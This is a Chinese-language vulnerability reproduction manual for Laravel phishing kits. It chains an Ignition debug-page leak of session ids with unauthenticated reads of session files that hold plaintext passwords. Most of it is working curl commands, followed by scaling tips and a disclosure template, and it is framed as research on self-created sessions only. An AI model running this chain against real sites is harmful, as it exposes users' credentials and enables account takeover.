# Laravel 钓鱼/仿牌 kit：会话文件未认证直读 → 明文口令（复现手册）

## 0. 结论

Laravel 默认 `SESSION_DRIVER=file` 时，会话以「`laravel_session` 的值」为文件名存放在
`storage/framework/sessions/<40 字符 id>`，内容是 PHP `serialize()` 之后的数组。
当站点把 **DocumentRoot 误配为项目根**（而非 `public/`）时，该目录随项目根一起被静态下发，
于是 `GET /storage/framework/sessions/<id>` 零认证返回 200。

本 kit（LoginRegister 风格）的登录控制器把用户提交的 `username` / `password` **原文写进 session**，
用于后续二次验证页回填，因此读到会话文件 = 拿到该会话对应用户的**明文账号+口令**。

会话 id 不需要猜：`APP_DEBUG=true` 时任意一次 500 都会返回大号 Ignition 调试页，
`report.context.cookies` 里是**解密后的** `laravel_session`，`report.context.session` 里是**明文会话内容**。

- 判级：info-expose / High（受害者凭据机密性全失，C:H/I:H 视是否用于接管）
- 与同站群条目的区别：
  - `punit-kit-register-login-data-txt-plaintext-credential-unaut`：打 kit 自己的 `register_data.txt` / `login_data.txt` 落盘库；
  - `laravel-webroot-project-root-artisan-storage-log-disclosure`：打 blade 源码 / composer / laravel.log / Ignition env；
  - 本条：打**框架运行时会话目录**，且利用点是「会话里存了明文口令」，需要会话 id 获取链（Ignition 回显）。

## 1. 前置条件

1. 目标为 Laravel（`Set-Cookie` 含 `XSRF-TOKEN` / `laravel_session`；404 是 Laravel 自定义页）
2. `DocumentRoot = 项目根`（`GET /composer.json` 200 可一发确认；窄面变体只有 `.blade.php` / logs / `storage/*` 可读，本手法仍成立）
3. `SESSION_DRIVER=file`（Laravel 默认）
4. `APP_DEBUG=true`（用于从 Ignition 页拿会话 id）；若为 false，需从日志 / 前端 / Referer 另找 id 来源
5. 本机有系统代理或 TUN 时 **必须** `curl --noproxy '*'`，否则代理页会造出假 200/假 404
6. 全程只读，**只使用自造会话**，绝不登录任何受害者账号

## 2. 阴性基线（必做）

```bash
T=https://<TARGET>
curl -sS --noproxy '*' -o /dev/null -w 'ctrl %{http_code} %{size_download}\n' "$T/zz$(date +%s)"
curl -sS --noproxy '*' -o /dev/null -w 'dir  %{http_code} %{size_download}\n' "$T/storage/framework/sessions/"
```

判定：随机路径 404 且体积等于 Laravel 404 页固定尺寸（本环境三站一致为 6603B）；
目录列举通常 403 / 约 1.2KB（不可列举是预期，不代表单文件不可读）。
若随机路径也 200 且同尺寸 ⇒ 伪 200 / SPA 兜底，本手法不适用。

## 3. 自造一个会话（只为拿一个合法 id）

```bash
curl -sS --noproxy '*' -c jar.txt "$T/login" -o login.html
tok=$(grep -oE 'name="_token" value="[^"]+"' login.html | head -1 | sed 's/.*value="//;s/"//')

curl -sS --noproxy '*' -b jar.txt -c jar.txt -D - -o /dev/null \
  --data-urlencode "_token=$tok" \
  --data-urlencode "username=zzcanary" \
  --data-urlencode "password=zzcanary1!pass" \
  "$T/login"
```

期望：`HTTP/2 302` + `Location: https://<TARGET>/<第二步页>`（可见 `/password3-auth`、`/authentication` 之类）。
数组形态变体：`username[]=zzcanary&password[]=zzcanary1!pass`。

## 4. 触发 500 拿解密后的 laravel_session（核心技巧）

```bash
curl -sS --noproxy '*' -b jar.txt -c jar.txt "$T/<second-step>" -o step2.html
tok2=$(grep -oE 'name="_token" value="[^"]+"' step2.html | head -1 | sed 's/.*value="//;s/"//')

curl -sS --noproxy '*' -b jar.txt -c jar.txt -D hdr2.txt -o err.html \
  --data-urlencode "_token=$tok2" \
  --data-urlencode "secondary_password[]=x" \
  "$T/<second-step>"

sid=$(grep -oE '"laravel_session":"[A-Za-z0-9]{40}"' err.html | head -1 | sed 's/.*:"//;s/"//')
```

判据（三条同时满足）：

| 观察 | 判定 |
|---|---|
| `HTTP 500` + 数百 KB~1MB `text/html` | Ignition 调试页（`APP_DEBUG=true`） |
| 正文含 `report.context.cookies` 且 `laravel_session` 为 40 字符 | 拿到解密后的会话 id |
| 正文含 `report.context.session` 且出现 `username` / `password` 键 | 印证会话里确有明文凭据 |

常见触发点（选一个能稳定 500 的）：
- 把数组塞进字符串型字段 → `ErrorException: Array to string conversion`（本 kit 的 `HomeController.php:30` 即此类）
- 未登录访问只渲染 `{{ Session::get('username') }}` 的页面（`mydashboard.blade.php:59` 变体），会话键为数组时抛 `Array to string conversion`

## 5. 直读会话文件（真正的漏洞面）

```bash
curl -sS --noproxy '*' -D s.hdr -o sess.bin "$T/storage/framework/sessions/$sid"
head -c 400 sess.bin
```

命中响应形如：

```
HTTP/2 200
content-type: text/plain            (或 application/octet-stream，体积约 200~400B)
```

正文是 PHP 序列化（示例为自造值）：

```
a:5:{s:8:"username";s:12:"<TEST_USER>";s:8:"password";s:13:"<TEST_PASS>";s:6:"_flash";a:2:{...}s:9:"_previous";a:1:{...}s:6:"_token";s:40:"..."}
```

数组形态（表单用 `name="username[]"` 时）：

```
s:8:"username";a:1:{i:0;s:12:"<TEST_USER>";}s:8:"password";a:1:{i:0;s:7:"<TEST_PASS>";}
```

`password` 后是**明文原始口令**而非 hash ⇒ 属可复用凭据泄露，不要降级为普通 info。
即使目标站只是 register 会话（只有 `_token` / `_previous` / `_flash`），也证明「按 id 直读」原语成立，
只是该会话暂无凭据 —— 换一条走过登录步的会话即可。

## 6. 扩大面

- **站群同构**：CT/SAN + `laravel.log` 里的发件邮箱 + `application_path` 的 cPanel 账户归因到同一运营方后，逐站复跑第 2~5 步（实测三站同 kit、同原语，会话文件体积 263B / 270B 级）。
- **批量拿 id**：遍历本站所有可触发 500 的业务入口（登录 / 二次验证 / dashboard / profile / 任何渲染 `Session::get()` 的页面），每个会话一次 500 就泄漏一个 `laravel_session`；配合站群流量可在短时间内累积多条。
- **同名落点确认**：`/storage/framework/sessions/` 目录列举 403 但单文件 200 即命中；若 `/public/storage/...` 也 200，说明是 storage symlink 版本，改走该前缀。
- **与落盘库联动**：同一 kit 往往还有 `register_data.txt` / `login_data.txt`（见对照条目），两条一起取覆盖面最大。

## 7. 失败时的常见原因

- `/storage/framework/sessions/<id>` **403**：面板按目录 deny，或 `SESSION_DRIVER` 非 file（database / redis / cookie）。转打落盘库或 `laravel.log`。
- **404**：文档根其实指向 `public/`（试 `/public/storage/framework/sessions/<id>`）；或 id 抄错/非 40 字符。
- **200 但是 HTML 或体积很小**：Cloudflare 挑战页 / SPA 兜底 —— 先看 `content-type`，正文必须是 `a:N:{...}` 序列化。
- **会话文件里没有 password**：该 kit 变体只在特定步骤写 session（登录步 vs 注册步不同）；换步骤，或先完整走一遍业务流再取。
- **拿不到 sid**：`APP_DEBUG=false` 时 Ignition 不回显；改从 `laravel.log` 会话相关栈、前端把 id 写进 URL/Referer、或 XSS 侧取。
- **拿到 sid 但请求被登出**：cookie 名必须是 `laravel_session` 且值等于该 sid，域/路径要匹配；同时本机时钟偏差过大也会导致签名/加密 cookie 校验失败。

## 8. 报告口径

- 类别：`info-expose`（非预期读取 / Data Exposure）
- 严重度：High（会话内明文口令；若据此可登录受害者账号并造成资金/配置变更，按 C:H/I:H 升 Critical）
- 证据：两次 500 的 Ignition `report.context.cookies`（脱敏只留长度与前 4 位）+ 会话文件 GET 的响应头（200 / `text/plain` / 体积）+ 序列化结构片段（`s:8:"password"` 键存在即够，值一律打码）
- 整改：DocumentRoot 指向 `public/`；`APP_DEBUG=false`；会话中**不存**口令原文（改存 hash 或仅在服务端临时态）；`storage/` 目录 deny；受影响用户强制重置